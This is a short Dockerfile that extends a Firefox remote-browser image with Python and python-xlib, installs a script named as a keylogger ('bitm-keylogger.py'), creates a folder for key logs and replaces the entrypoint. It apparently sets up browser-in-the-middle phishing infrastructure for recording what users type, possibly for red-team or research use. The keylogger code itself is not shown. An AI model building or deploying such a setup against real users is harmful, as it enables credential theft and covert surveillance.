FROM jlesage/firefox:latest

# X11 keylogger (Python + python-xlib, Record extension)
# py3-xlib is in community repo (Alpine)
RUN grep -q 'community' /etc/apk/repositories || \
    echo "http://dl-cdn.alpinelinux.org/alpine/edge/community" >> /etc/apk/repositories
RUN apk add --no-cache python3 py3-xlib curl
COPY ./bitm-keylogger.py /usr/local/bin/bitm-keylogger.py
RUN chmod +x /usr/local/bin/bitm-keylogger.py
RUN mkdir -p /opt/bitm-keylogs

COPY ./entrypoint.sh /entrypoint-patch.sh

EXPOSE 5800

RUN chmod +x /entrypoint-patch.sh

ENTRYPOINT ["/entrypoint-patch.sh"]
